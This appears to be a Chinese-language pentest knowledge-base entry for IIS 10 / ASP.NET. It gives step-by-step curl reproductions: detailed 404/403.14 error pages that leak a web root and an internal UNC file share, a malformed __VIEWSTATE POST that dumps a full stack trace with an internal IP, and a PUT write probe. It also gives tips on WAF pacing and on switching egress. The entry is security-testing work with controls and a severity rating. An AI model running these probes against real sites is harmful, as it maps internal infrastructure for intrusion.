# IIS10 + ASP.NET：畸形 __VIEWSTATE 触发完整 YSOD & 403.14 泄露 UNC 共享

> 同目标另有一条「IIS 10.0 404.0 详细错误页物理路径泄露」（kb id=662）——
> 那条只给 Web 物理根；本条给**编译临时目录绝对路径 + 精确运行时版本 + 内部回源 IP + 内网 UNC 共享**，
> 触发点与泄露面都不同，二者互补使用。

## 前置条件

- 源站：Microsoft IIS 10.0 + ASP.NET WebForms（响应头 `X-Powered-By: ASP.NET`、`X-AspNet-Version: 4.0.30319`）。
- `system.web/customErrors mode="Off"`（否则只给自定义错误页，无堆栈/路径）。
- `system.webServer/httpErrors errorMode="Detailed"`（否则 404.0/403.14 不回显物理路径）。
- 入口是 `.aspx` 且页面含 `__VIEWSTATE` / `__EVENTVALIDATION` 隐藏域（先 GET 页面确认）。
- 无认证要求；但**必须能回源**。本例本机直连 https 全 000、平台记录代理 502，换到自建 VPS 直连才通。
- 前置 WAF（本例 openresty + 阿里云 WAF）：请求间隔 ≥3s；异常 Host 被 410、直接请求 web.config 被 405 页拦截。

## 复现

### 0) 基线
```bash
curl -sk -D- -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36" \
  "https://<TARGET_HOST>/" -o root.html
```
实测：`200 OK`，`Content-Length: 14453`，`X-Powered-By: ASP.NET`，`X-AspNet-Version: 4.0.30319`，gb2312 登录壳页。

### 1) IIS 详细错误页（拿 Web 根）
```bash
curl -sk -D- "https://<TARGET_HOST>/<RANDOM>/Nonexist" -o i404.html
```
实测：`404`，4737~4761B，`<title>IIS 10.0 详细错误 - 404.0 - Not Found</title>`，
物理路径 `e:\wwwroot\<site>\WebRoot\<RANDOM>\Nonexist`，错误代码 `0x80070002`，登录方法/用户 `匿名/匿名`。

### 2) 目录请求 → 403.14，判是否共享虚目录
```bash
curl -sk -D- "https://<TARGET_HOST>/Upload/" -o up403.html
```
实测：`403`，4965B，`<title>IIS 10.0 详细错误 - 403.14 - Forbidden</title>`，
**物理路径 `\\10.135.140.209\erp\nderp_upload\`**，登录方法 `匿名`。
→ 该站点 `/Upload/` 是映射到内网文件服务器的虚目录，直接给出横向坐标与文件落地目标。

### 3) 核心：畸形 ViewState → 500 完整 YSOD
```bash
curl -sk -D- -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data '__VIEWSTATE=ZZQBAD29228&__EVENTVALIDATION=ZZQBAD&__EVENTTARGET=&__EVENTARGUMENT=' \
  "https://<TARGET_HOST>/Default.aspx" -o ysod.html
```
实测：`500 Internal Server Error`，`Content-Length: 7494`，`Content-Type: text/html; charset=gb2312`。

正文关键字段（YSOD）：
```
异常详细信息: System.Web.HttpException: 此页的状态信息无效，可能已损坏。
源文件: c:\Windows\Microsoft.NET\Framework\v4.0.30319\Temporary ASP.NET Files\root\8ba00b95\3475049e\App_Web_default.aspx.cdcab7d2.afss6wf3.0.cs
版本信息: Microsoft .NET Framework 版本:4.0.30319; ASP.NET 版本:4.7.4136.0
Client IP: 10.135.251.163   Port: 17744   Path: /Default.aspx
ViewState: ZZQBAD29228
User-Agent: <原样回显>
```
泄露物：编译临时文件绝对路径（可用于推断应用目录/程序集名）、精确运行时版本、
完整 System.Web 调用栈、**内部回源 IP**、以及原样回显的 Path/UA/ViewState。

### 4) 阴性对照（必做）
```bash
curl -sk -D- -X POST --data '__EVENTVALIDATION=ZZQBAD' "https://<TARGET_HOST>/Default.aspx" -o ctl.html
```
实测：`200`，`14453B`（正常登录壳）。证明 500 来自 ViewState 反序列化失败，不是 WAF 伪造的错误页。

### 5) 顺手判写（不要跳）
```bash
curl -sk -D- -X PUT --data 'marker' "https://<TARGET_HOST>/Upload/<RANDOM>.txt"
curl -sk -D- "https://<TARGET_HOST>/Upload/<RANDOM>.txt"
```
实测：`405.0 Method Not Allowed` → 无 WebDAV/PUT 写；随后 GET 为 `404.0`。

## 判据

三条同时满足即成立：
1. `POST .aspx` 带畸形 `__VIEWSTATE` 返回 **500**，且正文含 `Temporary ASP.NET Files\...\.cs` 绝对路径 + 精确 `.NET/ASP.NET 版本`；
2. 去掉 `__VIEWSTATE` 的阴性对照返回 **200** 正常页（排除 WAF 伪 500）；
3. 目录/不存在路径请求返回 IIS 详细错误页，含**盘符绝对路径或 UNC 路径** + `登录方法: 匿名`。

## 失败时的常见原因

- `customErrors mode="On"` / 全局 `Application_Error` 吞异常 → 无堆栈。
- `httpErrors errorMode="Custom"` → 无物理路径，只走 404.0 那条会同时失效。
- 目标不是 WebForms：GET 首页 grep `__VIEWSTATE`，没有就换 `.aspx` 入口或放弃。
- 畸形串被 WAF 直接拦：对比阴性对照字节数；把 payload 缩短成 `__VIEWSTATE=x` 再试。
- 出口回源不通：返回 `000`（直连失败）或 `502`（代理握手失败）时**不能判阴性**，换可回源的 VPS/出口重试。
- `/Upload/` 返回 200 目录列表或 404 → 不是共享虚目录，本题第二条泄露面不成立。

## 价值与收口

- 得到三样坐标：Web 物理根（`e:\wwwroot\<site>\WebRoot`）、编译临时目录路径、**内网文件服务器 UNC 共享**。
- 精确版本 `ASP.NET 4.7.4136.0 / .NET 4.0.30319` 可对已知漏洞面做版本比对（本身不构成漏洞）。
- 未取得凭据、会话、文件写，也没有业务数据 → 定级 **low**，不要拿它当「服务器权限/数据库」证据。
- 本条的阴性结论同样值钱：`PUT` 405.0 + 后续 GET 404.0 → 该 `/Upload/` **无写入口**，别在 WebDAV 上继续投入。
